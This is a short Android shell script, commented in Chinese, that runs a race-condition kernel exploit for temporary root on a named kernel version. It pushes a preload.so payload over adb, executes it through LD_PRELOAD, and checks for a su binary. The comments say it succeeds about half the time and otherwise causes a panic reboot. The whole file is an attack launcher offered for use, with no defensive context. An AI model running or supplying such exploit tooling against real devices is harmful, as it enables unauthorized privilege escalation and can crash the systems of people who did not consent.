# 20-root-preload.sh —— preload 型临时 root（对应内核 6.12.58-ab15213644 等）
# 用法:
#   adb push preload.so /data/local/tmp/
#   adb push scripts/20-root-preload.sh /data/local/tmp/
#   adb shell "su 不需要 —— 直接: sh /data/local/tmp/20-root-preload.sh"
#
# 说明: 竞态利用，命中率约 1/2，失败表现为 panic 重启（数据不丢，但会中断操作）。

set -u
PAYLOAD=/data/local/tmp/preload.so
TIMEOUT=90

if [ ! -f "$PAYLOAD" ]; then
  echo "缺少 $PAYLOAD"
  exit 1
fi

echo "=== kernel: $(uname -r) ==="
chmod 755 "$PAYLOAD" 2>/dev/null

echo "=== 尝试提权（最多 ${TIMEOUT}s）==="
timeout $TIMEOUT sh -c "LD_PRELOAD=$PAYLOAD id" 2>&1 | tail -12

echo "=== 检查 su ==="
if [ -x /data/local/tmp/su ]; then
  /data/local/tmp/su -c id 2>&1 | head -1
else
  echo "/data/local/tmp/su 不存在 —— 本次未成功"
fi
